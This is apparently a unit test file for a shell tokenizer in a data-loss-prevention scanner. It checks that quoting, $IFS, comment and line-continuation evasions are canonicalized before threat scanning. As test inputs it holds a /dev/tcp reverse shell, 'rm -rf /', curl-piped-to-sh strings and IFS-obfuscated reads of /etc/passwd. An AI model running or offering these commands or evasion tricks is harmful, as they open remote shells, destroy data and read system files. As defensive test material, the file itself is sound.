// Unit tests for the shell tokenizer/canonicalizer in dist/dlp/shell-ast.js.
// Subject de-obfuscates a command to canonical argv/segments so the threat catalog can scan it,
// defeating quoting/splitting/whitespace/comment/line-continuation evasions. Best-effort; never throws.
import { test } from "node:test";
import assert from "node:assert/strict";
import { parseShell, canonicalize } from "../dist/dlp/shell-ast.js";

// ---- basic tokenizing / simple commands -----------------------------------

test("simple command splits into one segment with argv tokens", () => {
  const segs = parseShell("ls -la /tmp");
  assert.equal(segs.length, 1);
  assert.deepEqual(segs[0].argv, ["ls", "-la", "/tmp"]);
  assert.equal(segs[0].op, null);
});

test("runs of whitespace (space/tab) collapse to token boundaries", () => {
  const segs = parseShell("echo\t \thello   world");
  assert.deepEqual(segs[0].argv, ["echo", "hello", "world"]);
});

test("carriage return is treated as whitespace, not a token", () => {
  const segs = parseShell("echo\rhi");
  assert.deepEqual(segs[0].argv, ["echo", "hi"]);
});

// ---- empty / whitespace-only input ----------------------------------------

test("empty string yields no segments", () => {
  assert.deepEqual(parseShell(""), []);
});

test("whitespace-only input yields no segments", () => {
  assert.deepEqual(parseShell("   \t\r "), []);
});

test("null/undefined coerce to empty (never throws)", () => {
  assert.deepEqual(parseShell(null), []);
  assert.deepEqual(parseShell(undefined), []);
});

// ---- pipes | ---------------------------------------------------------------

test("pipe splits into two segments carrying the | operator", () => {
  const segs = parseShell("curl x | sh");
  assert.equal(segs.length, 2);
  assert.deepEqual(segs[0].argv, ["curl", "x"]);
  assert.equal(segs[0].op, "|");
  assert.deepEqual(segs[1].argv, ["sh"]);
  assert.equal(segs[1].op, null);
});

test("double pipe || is an OR-list operator", () => {
  const segs = parseShell("a || b");
  assert.equal(segs[0].op, "||");
  assert.deepEqual(segs[1].argv, ["b"]);
});

// ---- sequencing ; && || & --------------------------------------------------

test("semicolon sequences commands", () => {
  const segs = parseShell("a; b");
  assert.equal(segs[0].op, ";");
  assert.deepEqual(segs[1].argv, ["b"]);
});

test("&& is an AND-list operator", () => {
  const segs = parseShell("make && ./run");
  assert.equal(segs[0].op, "&&");
});

test("lone & is a background/list separator", () => {
  const segs = parseShell("rm -rf /&whoami");
  assert.equal(segs.length, 2);
  assert.deepEqual(segs[0].argv, ["rm", "-rf", "/"]);
  assert.equal(segs[0].op, "&");
  assert.deepEqual(segs[1].argv, ["whoami"]);
});

test("newline separates segments with a newline operator", () => {
  const segs = parseShell("a\nb");
  assert.equal(segs[0].op, "\n");
  assert.deepEqual(segs[1].argv, ["b"]);
});

// ---- fd-dup redirects stay as token text (reverse-shell survival) ----------

test("2>&1 fd-dup keeps & as text, not a separator", () => {
  const segs = parseShell("bash -i >& /dev/tcp/1.2.3.4/9 0>&1");
  // must remain ONE segment (no & split)
  assert.equal(segs.length, 1);
  assert.ok(segs[0].argv.some((t) => t.includes(">&") || t === "0>&1"));
});

test("&> redirect (ampersand followed by >) keeps & as text", () => {
  const segs = parseShell("cmd &>out");
  assert.equal(segs.length, 1);
  assert.ok(segs[0].argv.some((t) => t.includes("&>")));
});

// ---- quoting: single / double / escaped ------------------------------------

test("single quotes keep contents literal including spaces", () => {
  const segs = parseShell("echo 'a b c'");
  assert.deepEqual(segs[0].argv, ["echo", "a b c"]);
});

test("single-quoted metacharacters are not operators", () => {
  const segs = parseShell("echo 'a | b ; c'");
  assert.equal(segs.length, 1);
  assert.deepEqual(segs[0].argv, ["echo", "a | b ; c"]);
});

test("double quotes keep spaces but honor \\\" \\\\ \\$ \\` escapes", () => {
  const segs = parseShell('echo "a \\" \\\\ \\$ \\` b"');
  assert.equal(segs.length, 1);
  assert.deepEqual(segs[0].argv, ["echo", 'a " \\ $ ` b']);
});

test("unrecognized escape inside double quotes is kept verbatim", () => {
  const segs = parseShell('echo "a\\nb"');
  assert.deepEqual(segs[0].argv, ["echo", "a\\nb"]);
});

test("backslash escape unquoted makes next char literal", () => {
  const segs = parseShell("echo a\\ b");
  assert.deepEqual(segs[0].argv, ["echo", "a b"]);
});

test("backslash-newline is a line continuation (joins tokens)", () => {
  const segs = parseShell("cu\\\nrl");
  assert.deepEqual(segs[0].argv, ["curl"]);
});

test("trailing backslash at end of input is dropped safely", () => {
  const segs = parseShell("echo hi\\");
  assert.deepEqual(segs[0].argv, ["echo", "hi"]);
});

test("empty single-quoted string still starts a token", () => {
  const segs = parseShell("echo ''");
  assert.deepEqual(segs[0].argv, ["echo", ""]);
});

// ---- $IFS / ${IFS} word-splitting evasions ---------------------------------

test("$IFS acts as a word separator", () => {
  const segs = parseShell("cat$IFS/etc/passwd");
  assert.deepEqual(segs[0].argv, ["cat", "/etc/passwd"]);
});

test("$IFS followed by identifier char is NOT the separator", () => {
  const segs = parseShell("echo $IFSX");
  // $IFSX is not the IFS separator; kept as literal token text
  assert.deepEqual(segs[0].argv, ["echo", "$IFSX"]);
});

test("${IFS} brace form acts as a word separator", () => {
  const segs = parseShell("curl${IFS}x|sh");
  assert.equal(segs.length, 2);
  assert.deepEqual(segs[0].argv, ["curl", "x"]);
  assert.deepEqual(segs[1].argv, ["sh"]);
});

test("${IFS...} with modifier still splits", () => {
  const segs = parseShell("cat${IFS:-x}/etc/passwd");
  assert.deepEqual(segs[0].argv, ["cat", "/etc/passwd"]);
});

test("non-IFS ${VAR} is kept as literal token text", () => {
  const segs = parseShell("echo ${HOME}/x");
  assert.deepEqual(segs[0].argv, ["echo", "${HOME}/x"]);
});

test("unterminated ${ ... consumes rest as literal", () => {
  const segs = parseShell("echo ${HOME");
  assert.deepEqual(segs[0].argv, ["echo", "${HOME"]);
});

test("unterminated ${IFS ... splits and consumes rest", () => {
  const segs = parseShell("cat${IFS");
  // /^IFS/ matches, endTok, consume to end -> just "cat"
  assert.deepEqual(segs[0].argv, ["cat"]);
});

test("bare $ not matching IFS is literal", () => {
  const segs = parseShell("echo $HOME");
  assert.deepEqual(segs[0].argv, ["echo", "$HOME"]);
});

// ---- comments --------------------------------------------------------------

test("# at token start begins a comment to end of line", () => {
  const segs = parseShell("ls # a comment here");
  assert.deepEqual(segs[0].argv, ["ls"]);
});

test("# not at token start is literal (part of a token)", () => {
  const segs = parseShell("echo a#b");
  assert.deepEqual(segs[0].argv, ["echo", "a#b"]);
});

test("comment stops at newline; next line is a new segment", () => {
  const segs = parseShell("ls #c\nwhoami");
  assert.equal(segs.length, 2);
  assert.deepEqual(segs[0].argv, ["ls"]);
  assert.deepEqual(segs[1].argv, ["whoami"]);
});

// ---- env-var assignments (kept as ordinary tokens) -------------------------

test("env-var assignment prefix is preserved as a token", () => {
  const segs = parseShell("FOO=bar env");
  assert.deepEqual(segs[0].argv, ["FOO=bar", "env"]);
});

// ---- subshell $( ) and backticks (NOT expanded, kept literal) --------------

test("command substitution $(...) is kept as literal token text", () => {
  const segs = parseShell("echo $(whoami)");
  assert.equal(segs.length, 1);
  assert.deepEqual(segs[0].argv, ["echo", "$(whoami)"]);
});

test("backtick substitution is kept as literal token text", () => {
  const segs = parseShell("echo `id`");
  assert.equal(segs.length, 1);
  assert.deepEqual(segs[0].argv, ["echo", "`id`"]);
});

// ---- redirects > >> < ------------------------------------------------------

test("redirect operators are kept as ordinary token characters", () => {
  const segs = parseShell("echo hi > out.txt");
  assert.equal(segs.length, 1);
  assert.ok(segs[0].argv.includes(">"));
  assert.ok(segs[0].argv.includes("out.txt"));
});

test("append and input redirects survive as tokens", () => {
  const segs = parseShell("cat < in >> out");
  assert.ok(segs[0].argv.includes("<"));
  assert.ok(segs[0].argv.includes(">>"));
});

// ---- boundaries: CAP + long input, unicode ---------------------------------

test("input beyond the 8192 CAP is truncated (bounded pass)", () => {
  const long = "a".repeat(9000);
  const segs = parseShell(long);
  assert.equal(segs[0].argv[0].length, 8192);
});

test("unicode is preserved verbatim in tokens", () => {
  const segs = parseShell("echo 日本語 café");
  assert.deepEqual(segs[0].argv, ["echo", "日本語", "café"]);
});

test("trailing operator yields a segment with empty argv but the op", () => {
  const segs = parseShell("ls;");
  // filter keeps the last segment because it has an op even with empty argv
  const last = segs[segs.length - 1];
  assert.deepEqual(segs[0].argv, ["ls"]);
  assert.equal(segs[0].op, ";");
  // last (post-;) has empty argv but op null and is filtered out -> only 1 seg
  assert.equal(segs.length, 1);
});

// ---- canonicalize ----------------------------------------------------------

test("canonicalize de-obfuscates IFS + pipe evasion", () => {
  assert.equal(canonicalize("curl${IFS}x|sh"), "curl x | sh");
});

test("canonicalize collapses whitespace and joins segments", () => {
  assert.equal(canonicalize("ls   -la  ;  whoami"), "ls -la ; whoami");
});

test("canonicalize drops the newline operator (not emitted as text)", () => {
  assert.equal(canonicalize("a\nb"), "a b");
});

test("canonicalize of empty input is the empty string", () => {
  assert.equal(canonicalize(""), "");
});

test("canonicalize preserves && between segments", () => {
  assert.equal(canonicalize("make&&run"), "make && run");
});

test("canonicalize resolves single-quote splitting evasion", () => {
  assert.equal(canonicalize("c''url http://x | sh"), "curl http://x | sh");
});
